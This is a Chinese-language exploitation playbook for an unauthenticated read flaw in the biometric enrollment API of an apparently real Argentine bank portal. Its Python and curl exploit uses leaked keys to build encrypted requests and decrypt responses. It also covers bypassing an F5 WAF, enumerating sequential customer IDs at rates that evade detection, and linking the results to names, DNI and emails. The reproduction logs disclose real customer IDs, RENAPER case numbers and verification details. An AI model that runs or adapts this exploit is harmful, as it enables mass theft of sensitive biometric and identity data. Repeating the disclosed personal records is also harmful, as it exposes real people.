# 生物识别 enrolamiento 接口未授权读取（RSA 信封 + AES 响应 + 404 二分 oracle + POST 穿 F5）

> 与同族条目的关系：`spa-env-settings-json-unauth-apikey-expose` 负责「前端 settings.json 匿名可读、泄露凭据」，
> `referidos-api-apigateway-idor-unauth-idpersona` 是同一套门户里**另一个业务模块**（推荐）的 IDOR。
> 本文是同一门户 `/obi/usuarios/` 下**生物识别模块**的未授权读取，入口、信封算法与 oracle 都不同，单独成条。
> 批量收割脚本见 `obi-biometria-idpersona-batch-harvest-supervielle`。

## 0. 家族特征（打同类站先认这几条）

- 门户是 SPA，部署前缀形如 `/obi/<模块>/`；
- `assets/environment-specific-settings/settings.json` **匿名可直读**，内含：
  - `publicKey`：RSA-2048 公钥，DER/base64 编码（用于加密请求业务参数）；
  - `aesKey`：16 字节对称密钥（用于解密响应体）；
- 业务 API 形如 `/obi/usuarios/api/<module>/<action>`；
- 请求与响应统一为 `{"data": "..."}` 信封：
  - 请求：`data = base64(RSA-OAEP-SHA256(publicKey, 业务参数明文))`；
  - 响应：`data = base64(AES-128-CBC(业务 JSON))`，**key = IV = aesKey 前 16 字节**，PKCS7 填充；
- 鉴权只有前端写死的应用级请求头（`X-Canal` / `X-Aplicacion` / `X-Usuario`），
  **没有会话、没有 token、没有数据归属校验**，对象完全由参数里的内部客户号 `id_persona` 决定。

## 1. 前置条件

1. 目标门户公网可达；
2. 能读 `settings.json` 拿到 `publicKey` 与 `aesKey`（若被搬走，改从主 bundle 里 grep `publicKey`/`aesKey`）；
3. 一个 8 位数字 `id_persona`（内部客户号，与登录账号解耦）；
   - 先用同门户的 `perfilV2/validacion-existencia` 确认真实客户，或按 8 位连号枚举；
4. 全程 `curl --noproxy '*'`（python 用 `requests.Session().trust_env=False` 或 urllib），
   否则本机代理可能返回 200 + 代理页造成假阳性；
5. 部分部署会按 TLS 指纹 RST python requests/urllib3 → 退回 urllib 或 curl 发包、Python 只做本地加解密。

## 2. 取公钥与对称密钥

```bash
curl -sS --noproxy '*' \
  "https://<SPA_HOST>/obi/usuarios/assets/environment-specific-settings/settings.json"
# 关注字段：publicKey（SPKI/DER base64，RSA-2048）、aesKey（16B ASCII），
# 以及 backendUrl / xCanal / xUsuario / xAplicacion（分流头取值）
```

## 3. 基线负控（判定「非预期」的前提，必须先做）

```bash
# a) GET 不通：接口只接受 POST
curl -sS --noproxy '*' -i \
  "https://<SPA_HOST>/obi/usuarios/api/biometria/enrolamiento?id_persona=<ID_PERSONA>"
# → HTTP 405，35B

# b) POST 一个明显不存在的 id，拿到 404 语义样本（Body 构造见第 4 节）
# → HTTP 404，439B，解密为 "Enrolamiento para el PersonId <ID> no encontrado"
```

200/404 必须随记录存在性二分：真实 id → 200 + 完整档案，不存在 id → 404 + NotFound，
这样才证明是真实查询而非固定回显（固定回显是最常见的误报来源）。

## 3.5 与边缘 WAF 的关系（本目标实测）

同一资源的另一读法 `GET /obi/usuarios/api/biometria/<id>/enrolamientos`
被 F5 BIG-IP ASM 按 URL×方法 命中，返回 **200/9819B「Solicitud Rechazada」拦截页**（不是业务数据）。

而 `POST /biometria/enrolamiento` + RSA 信封体**不触发该规则**，直接命中后端
`BiometriaController`，正常返回业务 JSON。判据：拦截页固定 9819B 且页面文案为
`Solicitud Rechazada`；业务页约 887B（200）或 439B（404）且 `data` 可解。

→ 通用打法：被 GET 规则挡住的资源，先试「换方法 + 套信封」，F5 ASM 的字面规则常不覆盖。

## 4. 请求构造与读取

```http
POST /obi/usuarios/api/biometria/enrolamiento HTTP/1.1
Host: <SPA_HOST>
Content-Type: application/json
X-Canal: obi
X-Aplicacion: fe-usuarios
X-Usuario: <8位id_persona>
Origin: https://<SPA_HOST>
Referer: https://<SPA_HOST>/obi/usuarios/

{"data":"<base64(RSA-OAEP-SHA256(publicKey, "<8位id_persona>"))>"}
```

信封生成 + 响应解密（Python，`cryptography`）：

```python
import base64, json, requests
from cryptography.hazmat.primitives import serialization, hashes
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding as sympad

SPA_HOST   = "<SPA_HOST>"
PUBLIC_B64 = "<settings.json 里的 publicKey，DER/SPKI 内容 base64>"
AES_KEY    = "<settings.json 里的 aesKey>".encode()[:16]   # 16B，key 与 IV 相同
ID_PERSONA = "12345678"                                     # 8 位内部客户号

pub = serialization.load_der_public_key(base64.b64decode(PUBLIC_B64))
env = base64.b64encode(pub.encrypt(
    ID_PERSONA.encode(),                                    # 纯数字字符串，不是 int
    padding.OAEP(mgf=padding.MGF1(hashes.SHA256()),
                 algorithm=hashes.SHA256(), label=None))).decode()

s = requests.Session(); s.trust_env = False                 # 直连，避开代理
r = s.post(f"https://{SPA_HOST}/obi/usuarios/api/biometria/enrolamiento",
           json={"data": env},
           headers={"Content-Type": "application/json",
                    "X-Canal": "obi", "X-Aplicacion": "fe-usuarios",
                    "X-Usuario": ID_PERSONA,
                    "Origin": f"https://{SPA_HOST}",
                    "Referer": f"https://{SPA_HOST}/obi/usuarios/"},
           timeout=20)

def decrypt(b64):                                           # AES-128-CBC, IV=key
    d = Cipher(algorithms.AES(AES_KEY), modes.CBC(AES_KEY)).decryptor()
    pt = d.update(base64.b64decode(b64)) + d.finalize()
    u = sympad.PKCS7(128).unpadder()
    return json.loads((u.update(pt) + u.finalize()).decode())

print(r.status_code, len(r.content), r.text[:80])
if r.status_code in (200, 404) and "data" in r.text:
    print(json.dumps(decrypt(r.json()["data"]), ensure_ascii=False, indent=1))
```

信封自检：把 `data` 换成对象（例如 `{"data": {"a": 1}}`）→ 期望 **400 且回显我方明文**
`... not in a correct format`。回显里出现自己的明文即证明 RSA 私钥侧已成功解密，
排除了「服务端根本没解信封、只是回固定错误」的可能。

## 5. 判据

成功（HTTP 200，实测 887B）解密后的完整字段集：

```json
{
  "id_enrolamiento": <登记记录号>,
  "id_persona": <8位客户号>,
  "similitud_obtenida_plantilla_facial_extendida": 0.99,
  "status_obtenido_plantilla_facial_extendida": "POSITIVE",
  "estado_enrolamiento": "CONFIRMED",
  "identificacion_digital": {
    "estado": "CONFIRMADO",
    "porcentaje_similitud_renaper": 97.0,
    "id_tramite": <RENAPER 工单号>
  },
  "autenticacion_habilitada": true,
  "registration_date": "<登记时间>",
  "canal_de_origen": "<来源渠道，如 APPJUB / MOBI>",
  "last_ok_validation_date": "<最近一次有效验证时间>"
}
```

- 全程无 Cookie / Authorization / 会话，仅应用级头 → **访问控制缺失**；
  （实测 `X-Canal`/`X-Aplicacion`/`X-Usuario` 去掉后业务对象照样返回；
  三态 Authorization —— 无头 / 随机 Bearer / 随机 Basic —— 返回同一业务对象。）
- 返回的是**他人**的生物识别登记状态、RENAPER 工单号、活体人脸相似度、最近验证时间与来源渠道；
- 两个相似度**别混读**：`similitud_obtenida_plantilla_facial_extendida`（0–1 标度，模板级）
  与 `identificacion_digital.porcentaje_similitud_renaper`（百分制，RENAPER 比对）；
- 404 = 该 id 没有 enrolamiento 记录，**不表示该客户不存在**；
  客户存在性要另用 `validacion-existencia` 确认。

## 6. 规模化枚举

- 对真实 `id_persona` 串行遍历（间隔 ≥2s，实测 3s 级无风控）；
- 负控：固定 5 个明显不存在的 8 位 id，确认全部 404；
- 实测样本：20 个真实 id → 19 个 200 且 `estado_enrolamiento=CONFIRMED`（命中率 95%），
  5 个不存在 id → 5/5 404（无误报）；另一轮 325 个连号 id → 97 份档案（29.8%）。
- `id_persona` 连号，与 `perfilV2` 同一号段空间：200 命中可再匿名调 perfilV2 关联姓名/DNI/邮箱。

## 7. 失败常见原因

| 现象 | 原因 |
|---|---|
| 405 | 用了 GET；该接口只接受 POST |
| 400 / 500 | `data` 信封格式错：必须 base64(RSA-OAEP-SHA256(publicKey, "纯数字字符串"))，不是明文、不是 JSON、不是 int |
| 400 且回显我方明文 | 信封正常（这是自检成功的信号），问题在明文类型/字段 |
| 200 + 9819B + 「Solicitud Rechazada」 | 被 F5 ASM 拦截页挡了（多见于 GET 形态/其他路径），不是业务响应；换方法+信封 |
| 加密报错 | publicKey 编码判断错（DER vs PEM）、或用了过期的公钥版本 |
| 解密乱码 | `aesKey` 取错、或 AES 模式/IV 与前端实现不一致（本目标为 AES-128-CBC，IV=key 前 16B） |
| 连接被 RST | F5 按 TLS 指纹拦 python requests/urllib3 → 用 urllib 或 curl 发包 |
| 误判「客户不存在」 | 把 404 当成不存在；404 只代表无 enrolamiento 记录 |
| 假 200 | 本机代理介入，未加 `--noproxy '*'` / 未设 trust_env=False |

## 8. 影响与边界

- 匿名者可按内部客户号批量读取：是否已做生物识别活体登记、登记状态、RENAPER 工单号、
  人脸比对相似度、最近验证时间、开户/登记来源渠道；
- 配合 `validacion-existencia` / `perfilV2` 可形成「姓名+DNI+邮箱+生物登记状态」台账，属敏感个人信息
  （阿根廷 Ley 25.326 语境下的生物识别/身份核验数据）；
- 同一资源的 GET 读法被边缘 WAF 挡住，但 POST 信封形态可穿透 —— 说明边缘规则不构成有效访问控制面；
- **边界**：该接口不返回影像/文档 URL、密码、token 或任何可用于登录的凭据，不能直接据此取得账号；
  其价值在于身份核验状态泄露与客户号枚举。修复需在服务端引入用户态鉴权与 `id_persona` 归属绑定，
  前端不得下发可用于生产接口的公钥/对称密钥组合。

## 9. 多次独立复现记录

- 第三次（2026-11-10，task#3 / finding_id=845）：python3.13 + requests(trust_env=False) + cryptography，零 Cookie/Authorization，间隔 3.6s；
  ① 匿名 settings.json → 200；② POST enrolamiento → 200/887B，解出第 5 节完整字段集（两真实 id 均 200）；
  ③ 负控 id=99999999 → 404/439B `{"estado":"NotFound","errores":[{"origen":"BiometriaController","detalle":"Enrolamiento para el PersonId 99999999 no encontrado"}]}`。
- 第四次（2026-11-13，task#3 / finding_id=1166）：本机 curl --noproxy '*' 直连，
  ①② 同上，解出 `similitud_obtenida_plantilla_facial_extendida=0.99/POSITIVE`、
  `porcentaje_similitud_renaper=97.00`、`id_tramite`、`registration_date=2022-07-27 16:18:59`；
  ③ 补做三态 Authorization 差分（无头 / 随机 Bearer / 随机 Basic）→ 返回同一业务对象。
- 第五次（2026-11-13，task#3 / finding_id=1214，证据 `/opt/artex/data/tasks/3/i45563/obi_enrol.py`）：
  python3 + requests + cryptography 构造 RSA-OAEP-SHA256 信封，零 Cookie 零 Authorization：
  ① GET settings.json → 200/2433B（publicKey=MIICIjANBg...，aesKey 16B）；
  ② id 13012578 → 200，解出 id_enrolamiento=2099751、CONFIRMED、模板相似度 0.99、
     RENAPER 97.0、id_tramite=2274325、canal_de_origen=APPJUB、registration_date=2022-07-27 16:18:59；
  ③ id 13000011 → 200，RENAPER 98.0、id_tramite=1564377、canal_de_origen=MOBI、
     last_ok_validation_date=2026-11-13 12:24:05；
  ④ 20512376 / 1608972 → 404 `Enrolamiento para el PersonId <id> no encontrado`（BiometriaController）→ 按 id 差分成立；
  ⑤ body 传对象 → 400 回显我方明文 `not in a correct format` → 证实信封被正确解密；
  ⑥ 对照：GET /biometria/{id}/enrolamientos → 200/9819B F5「Solicitud Rechazada」拦截页，
     本 POST 形态穿过该边缘规则直达 BiometriaController。
- 结论：200/404 随记录存在性二分，Authorization 无差分，且信封自检回显证明服务端真实解密查询 →
  按 `id_persona` 未授权读取成立。
  证伪条件：真实 id 与不存在 id 不再出现 200/404 分叉，或三态 Authorization 出现差分，
  或换不存在 id 也回同一 KYC 对象，或 AES 密文解不出上述字段。